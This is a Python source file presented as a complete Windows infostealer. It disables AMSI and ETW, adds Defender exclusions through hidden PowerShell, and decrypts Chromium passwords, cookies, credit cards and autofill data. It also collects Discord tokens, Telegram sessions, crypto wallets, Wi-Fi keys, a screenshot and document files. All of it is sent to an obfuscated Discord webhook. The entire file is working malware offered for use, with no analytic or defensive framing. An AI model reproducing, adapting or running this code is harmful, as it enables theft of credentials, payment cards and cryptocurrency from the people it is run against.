# stealer_ultimate.py
# best-in-class automatic stealer
# python 3.11+ | compile with nuitka --onefile --windows-disable-console
# features:
#   - discord / canary / ptb / lightcord tokens
#   - chromium browsers (chrome, edge, brave, opera, operagx, vivaldi, yandex)
#   - passwords + cookies + credit cards + autofill
#   - cookies grouped per site (ready for import)
#   - discord + telegram session files
#   - common crypto wallets + browser extension wallets
#   - system info + wifi passwords + screenshot
#   - desktop/docs/downloads loot zip
#   - amsi + etw patch + defender exclusion
#   - encrypted webhook, no console, fully automatic

import os
import sys
import json
import base64
import sqlite3
import shutil
import zipfile
import tempfile
import platform
import socket
import subprocess
import time
import random
import string
import ctypes
import re
import io
from pathlib import Path
from datetime import datetime

# encrypted webhook
_W = [104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,53,55,55,56,49,54,49,51,53,52,50,50,55,48,57,57,54,48,47,88,76,122,117,55,65,69,53,101,105,72,121,88,54,75,56,88,83,45,101,70,50,113,109,52,85,71,77,54,69,72,111,119,74,90,86,122,77,83,104,74,56,89,83,55,120,119,87,73,81,106,88,71,49,75,48,49,45,88,69,52,119,84,108,87,101,56,107]
WEBHOOK = "".join(chr(c) for c in _W)

LOCAL = os.getenv("LOCALAPPDATA")
ROAMING = os.getenv("APPDATA")
TEMP = tempfile.gettempdir()
USER = os.path.expanduser("~")

BROWSERS = {
    "Chrome": os.path.join(LOCAL, "Google", "Chrome", "User Data"),
    "Edge": os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
    "Brave": os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
    "Opera": os.path.join(ROAMING, "Opera Software", "Opera Stable"),
    "OperaGX": os.path.join(ROAMING, "Opera Software", "Opera GX Stable"),
    "Vivaldi": os.path.join(LOCAL, "Vivaldi", "User Data"),
    "Yandex": os.path.join(LOCAL, "Yandex", "YandexBrowser", "User Data"),
}

DISCORD_PATHS = [
    os.path.join(ROAMING, "discord"),
    os.path.join(ROAMING, "discordcanary"),
    os.path.join(ROAMING, "discordptb"),
    os.path.join(ROAMING, "Lightcord"),
    os.path.join(ROAMING, "discorddevelopment"),
]

WALLET_PATHS = {
    "Exodus": os.path.join(ROAMING, "Exodus", "exodus.wallet"),
    "Atomic": os.path.join(ROAMING, "atomic", "Local Storage", "leveldb"),
    "Electrum": os.path.join(ROAMING, "Electrum", "wallets"),
    "Coinomi": os.path.join(LOCAL, "Coinomi", "Coinomi", "wallets"),
    "Guarda": os.path.join(ROAMING, "Guarda", "Local Storage", "leveldb"),
    "Armory": os.path.join(ROAMING, "Armory"),
    "Bytecoin": os.path.join(ROAMING, "bytecoin"),
    "Jaxx": os.path.join(ROAMING, "com.liberty.jaxx", "IndexedDB"),
    "Zcash": os.path.join(ROAMING, "Zcash"),
}

EXTENSION_WALLETS = {
    "MetaMask": "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "Phantom": "bfnaelmomeimhlpmgjnjophhpkkoljpa",
    "Binance": "fhbohimaelbohpjbbldcngcnapndodjp",
    "Coinbase": "hnfanknocfeofbddgcijnmhnfnkdnaad",
    "Ronin": "fnjhmkhhmkbjkkabndcnnogagogbneec",
    "Trust": "egjidjbpglichdcondbcbdnbeeppgdph",
    "TronLink": "ibnejdfjmmkpcnlpebklmnkoeoihofec",
}

def _hide():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except: pass

def _amsi_patch():
    try:
        amsi = ctypes.windll.LoadLibrary("amsi.dll")
        addr = ctypes.windll.kernel32.GetProcAddress(amsi, b"AmsiScanBuffer")
        if addr:
            old = ctypes.c_ulong()
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 8, 0x40, ctypes.byref(old))
            ctypes.memmove(addr, b"\xB8\x57\x00\x07\x80\xC3", 6)
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 8, old.value, ctypes.byref(old))
    except: pass

def _etw_patch():
    try:
        ntdll = ctypes.windll.ntdll
        addr = ctypes.windll.kernel32.GetProcAddress(ntdll._handle, b"EtwEventWrite")
        if addr:
            old = ctypes.c_ulong()
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 4, 0x40, ctypes.byref(old))
            ctypes.memmove(addr, b"\xC3", 1)
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 4, old.value, ctypes.byref(old))
    except: pass

def _is_admin():
    try: return ctypes.windll.shell32.IsUserAnAdmin()
    except: return False

def _add_exclusion():
    if not _is_admin(): return
    self_path = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
    try:
        subprocess.run(f'powershell -NoP -W Hidden -C "Add-MpPreference -ExclusionPath \'{self_path}\'"', shell=True, capture_output=True, timeout=8)
        subprocess.run(f'powershell -NoP -W Hidden -C "Add-MpPreference -ExclusionPath \'{TEMP}\'"', shell=True, capture_output=True, timeout=8)
    except: pass

def _rand(n=10):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def get_master_key(path):
    try:
        from win32crypt import CryptUnprotectData
        ls = os.path.join(path, "Local State")
        if not os.path.exists(ls): return None
        with open(ls, "r", encoding="utf-8") as f:
            data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return CryptUnprotectData(enc, None, None, None, 0)[1]
    except: return None

def decrypt(buff, key):
    try:
        from Crypto.Cipher import AES
        iv, payload = buff[3:15], buff[15:]
        return AES.new(key, AES.MODE_GCM, iv).decrypt(payload)[:-16].decode(errors="ignore")
    except: return ""

def steal_tokens():
    tokens = set()
    # discord
    for path in DISCORD_PATHS:
        ldb = os.path.join(path, "Local Storage", "leveldb")
        if not os.path.isdir(ldb): continue
        for f in os.listdir(ldb):
            if not f.endswith((".log", ".ldb")): continue
            try:
                with open(os.path.join(ldb, f), "r", encoding="utf-8", errors="ignore") as file:
                    for m in re.finditer(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}", file.read()):
                        tokens.add(m.group())
            except: pass
    # browser discord tokens
    for name, path in BROWSERS.items():
        if not os.path.exists(path): continue
        key = get_master_key(path)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 8)]:
            ldb = os.path.join(path, profile, "Local Storage", "leveldb")
            if not os.path.isdir(ldb): continue
            for f in os.listdir(ldb):
                if not f.endswith((".log", ".ldb")): continue
                try:
                    with open(os.path.join(ldb, f), "r", encoding="utf-8", errors="ignore") as file:
                        for line in file:
                            for m in re.finditer(r"dQw4w9WgXcQ:[^\"\\]+", line):
                                try:
                                    dec = decrypt(base64.b64decode(m.group().split("dQw4w9WgXcQ:")[1]), key)
                                    if dec and len(dec) > 20: tokens.add(dec)
                                except: pass
                except: pass
    return list(tokens)

def steal_browser():
    passwords, cookies_by_site, cards, autofill = {}, {}, {}, {}
    for name, path in BROWSERS.items():
        if not os.path.exists(path): continue
        key = get_master_key(path)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 6)]:
            label = f"{name}_{profile}"

            # passwords
            db = os.path.join(path, profile, "Login Data")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand() + ".db")
                try:
                    shutil.copy2(db, tmp)
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    rows = []
                    for url, user, enc in cur.fetchall():
                        pwd = decrypt(enc, key) if enc else ""
                        if user or pwd: rows.append(f"{url} | {user} | {pwd}")
                    if rows: passwords[label] = rows
                    conn.close()
                except: pass
                finally:
                    if os.path.exists(tmp):
                        try: os.remove(tmp)
                        except: pass

            # cookies → grouped per host
            db = os.path.join(path, profile, "Network", "Cookies")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand() + ".db")
                try:
                    shutil.copy2(db, tmp)
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies")
                    site_map = {}
                    for host, cname, enc, path_, exp, secure, http in cur.fetchall():
                        val = decrypt(enc, key) if enc else ""
                        if not val: continue
                        site_map.setdefault(host, []).append({
                            "name": cname, "value": val, "path": path_,
                            "expires": exp, "secure": bool(secure), "httpOnly": bool(http)
                        })
                    if site_map: cookies_by_site[label] = site_map
                    conn.close()
                except: pass
                finally:
                    if os.path.exists(tmp):
                        try: os.remove(tmp)
                        except: pass

            # credit cards
            db = os.path.join(path, profile, "Web Data")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand() + ".db")
                try:
                    shutil.copy2(db, tmp)
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")
                    rows = []
                    for n, m, y, enc in cur.fetchall():
                        num = decrypt(enc, key) if enc else ""
                        if num: rows.append(f"{n} | {num} | {m}/{y}")
                    if rows: cards[label] = rows
                    # autofill
                    cur.execute("SELECT name, value FROM autofill")
                    af = [f"{n} | {v}" for n, v in cur.fetchall() if n and v]
                    if af: autofill[label] = af
                    conn.close()
                except: pass
                finally:
                    if os.path.exists(tmp):
                        try: os.remove(tmp)
                        except: pass
    return passwords, cookies_by_site, cards, autofill

def steal_wallets(base_zip):
    count = 0
    for name, path in WALLET_PATHS.items():
        if os.path.exists(path):
            try:
                if os.path.isdir(path):
                    for root, _, files in os.walk(path):
                        for f in files:
                            full = os.path.join(root, f)
                            arc = f"wallets/{name}/{os.path.relpath(full, path)}"
                            base_zip.write(full, arcname=arc)
                            count += 1
                else:
                    base_zip.write(path, arcname=f"wallets/{name}/{os.path.basename(path)}")
                    count += 1
            except: pass
    # extension wallets
    for bname, bpath in BROWSERS.items():
        if not os.path.exists(bpath): continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 4)]:
            ext_dir = os.path.join(bpath, profile, "Local Extension Settings")
            if not os.path.isdir(ext_dir): continue
            for wname, wid in EXTENSION_WALLETS.items():
                wpath = os.path.join(ext_dir, wid)
                if os.path.isdir(wpath):
                    try:
                        for root, _, files in os.walk(wpath):
                            for f in files:
                                full = os.path.join(root, f)
                                arc = f"wallets/ext_{wname}_{bname}/{os.path.relpath(full, wpath)}"
                                base_zip.write(full, arcname=arc)
                                count += 1
                    except: pass
    return count

def steal_telegram(base_zip):
    tdata = os.path.join(ROAMING, "Telegram Desktop", "tdata")
    if not os.path.isdir(tdata): return 0
    count = 0
    try:
        for root, _, files in os.walk(tdata):
            for f in files:
                if f.endswith((".json", ".key", "map")) or "key_" in f or f in ("settings", "usertag"):
                    full = os.path.join(root, f)
                    arc = f"telegram/{os.path.relpath(full, tdata)}"
                    base_zip.write(full, arcname=arc)
                    count += 1
    except: pass
    return count

def steal_discord_files(base_zip):
    count = 0
    for path in DISCORD_PATHS:
        if not os.path.isdir(path): continue
        for sub in ["Local Storage", "Session Storage", "IndexedDB"]:
            full = os.path.join(path, sub)
            if os.path.isdir(full):
                try:
                    for root, _, files in os.walk(full):
                        for f in files:
                            fp = os.path.join(root, f)
                            arc = f"discord/{os.path.basename(path)}/{sub}/{os.path.relpath(fp, full)}"
                            base_zip.write(fp, arcname=arc)
                            count += 1
                except: pass
    return count

def system_info():
    lines = [
        f"Time: {datetime.now().isoformat()}",
        f"User: {os.getlogin()}",
        f"Host: {socket.gethostname()}",
        f"OS: {platform.platform()}",
        f"CPU: {platform.processor()}",
        f"Admin: {_is_admin()}",
    ]
    try:
        import urllib.request
        ip = urllib.request.urlopen("https://api.ipify.org", timeout=6).read().decode()
        lines.append(f"IP: {ip}")
    except: lines.append("IP: n/a")
    # wifi
    try:
        out = subprocess.check_output("netsh wlan show profiles", shell=True, stderr=subprocess.DEVNULL).decode(errors="ignore")
        profiles = re.findall(r"All User Profile\s*:\s*(.*)", out)
        wifi = []
        for p in profiles[:15]:
            try:
                det = subprocess.check_output(f'netsh wlan show profile name="{p.strip()}" key=clear', shell=True, stderr=subprocess.DEVNULL).decode(errors="ignore")
                key = re.search(r"Key Content\s*:\s*(.*)", det)
                wifi.append(f"{p.strip()} | {key.group(1).strip() if key else 'none'}")
            except: pass
        if wifi: lines.append("WiFi:\n" + "\n".join(wifi))
    except: pass
    return "\n".join(lines)

def take_screenshot():
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format="PNG")
        return buf.getvalue()
    except: return None

def steal_files(base_zip):
    count = 0
    roots = [os.path.join(USER, d) for d in ("Desktop", "Documents", "Downloads")]
    exts = (".txt", ".pdf", ".doc", ".docx", ".xlsx", ".csv", ".json", ".db", ".sql",
            ".key", ".pem", ".wallet", ".seed", ".kdbx", ".rdp", ".ovpn", ".ppk")
    for root in roots:
        if not os.path.isdir(root): continue
        for dirpath, _, files in os.walk(root):
            for f in files:
                if f.lower().endswith(exts):
                    full = os.path.join(dirpath, f)
                    try:
                        if os.path.getsize(full) < 5_000_000:
                            base_zip.write(full, arcname=f"files/{os.path.basename(root)}/{f}")
                            count += 1
                    except: pass
    return count

def _post(content=None, embeds=None, files=None):
    import requests
    data = {}
    if content: data["content"] = content[:1990]
    if embeds: data["embeds"] = embeds
    try:
        if files:
            requests.post(WEBHOOK, data=data, files=files, timeout=30)
        else:
            requests.post(WEBHOOK, json=data, timeout=15)
    except: pass

def send_all(tokens, passwords, cookies_by_site, cards, autofill, sysinfo, zip_path, screenshot):
    # main embed
    total_cookies = sum(len(sites) for sites in cookies_by_site.values())
    total_pw = sum(len(v) for v in passwords.values())
    embed = {
        "title": "Ultimate Session",
        "color": 0x5865F2,
        "fields": [
            {"name": "Host", "value": f"```{sysinfo[:900]}```", "inline": False},
            {"name": "Tokens", "value": f"```{len(tokens)}```", "inline": True},
            {"name": "Passwords", "value": f"```{total_pw}```", "inline": True},
            {"name": "Cookie Sites", "value": f"```{total_cookies}```", "inline": True},
            {"name": "Cards", "value": f"```{sum(len(v) for v in cards.values())}```", "inline": True},
        ],
        "footer": {"text": "absolute MaHI"}
    }
    _post(embeds=[embed])

    if tokens:
        _post(content="**TOKENS**\n```" + "\n".join(tokens)[:1900] + "```")

    if passwords:
        text = ""
        for k, rows in passwords.items():
            text += f"\n[{k}]\n" + "\n".join(rows)
        _post(content="**PASSWORDS**\n```" + text[:1900] + "```")

    # cookies per site – send top sites
    if cookies_by_site:
        for browser, sites in list(cookies_by_site.items())[:3]:
            top = sorted(sites.items(), key=lambda x: -len(x[1]))[:8]
            text = f"[{browser}]\n"
            for host, ck in top:
                text += f"\n{host} ({len(ck)} cookies)\n"
                for c in ck[:6]:
                    text += f"  {c['name']} = {c['value'][:40]}\n"
            _post(content=f"**COOKIES**\n```{text[:1900]}```")

    if cards:
        text = ""
        for k, rows in cards.items():
            text += f"\n[{k}]\n" + "\n".join(rows)
        _post(content="**CARDS**\n```" + text[:1900] + "```")

    if screenshot:
        _post(content="screenshot", files={"file": ("screen.png", screenshot, "image/png")})

    if zip_path and os.path.exists(zip_path):
        try:
            with open(zip_path, "rb") as f:
                _post(content="full loot", files={"file": ("loot.zip", f)})
        except: pass
        try: os.remove(zip_path)
        except: pass

def main():
    _hide()
    _amsi_patch()
    _etw_patch()
    _add_exclusion()
    time.sleep(random.uniform(1.2, 3.5))

    tokens = steal_tokens()
    passwords, cookies_by_site, cards, autofill = steal_browser()
    sysinfo = system_info()
    screenshot = take_screenshot()

    zip_path = os.path.join(TEMP, _rand() + ".zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
        steal_wallets(z)
        steal_telegram(z)
        steal_discord_files(z)
        steal_files(z)
        # also dump full cookie json per browser for easy import
        for browser, sites in cookies_by_site.items():
            try:
                data = json.dumps(sites, indent=2)
                z.writestr(f"cookies/{browser}.json", data)
            except: pass

    send_all(tokens, passwords, cookies_by_site, cards, autofill, sysinfo, zip_path, screenshot)

if __name__ == "__main__":
    try:
        main()
    except Exception:
        pass
